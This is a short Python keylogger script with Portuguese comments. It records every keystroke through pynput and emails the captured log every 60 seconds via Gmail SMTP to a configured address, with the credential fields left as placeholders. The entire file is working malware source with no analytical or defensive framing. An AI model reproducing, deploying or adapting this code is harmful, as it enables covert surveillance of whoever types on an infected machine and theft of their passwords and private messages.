from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURAÇAÇÕES DE E-MAIL
EMAIL_ORIGEM = "..."
EMAIL_DESTINO = "..."
SENHA_EMAIL = "..."

def enviar_email():
    global log
    if not log:
        Timer(60, enviar_email).start()
        return

    msg = MIMEText(log)
    msg['subject'] = "Dados capturados pelo keylogger"
    msg['From'] = EMAIL_ORIGEM
    msg["to"] = EMAIL_DESTINO

    try:
        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.starttls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print("Erro ao enviar", e)

    log = ""

    # Agendar o envio do e-mail a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "<"
        else:
            pass # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()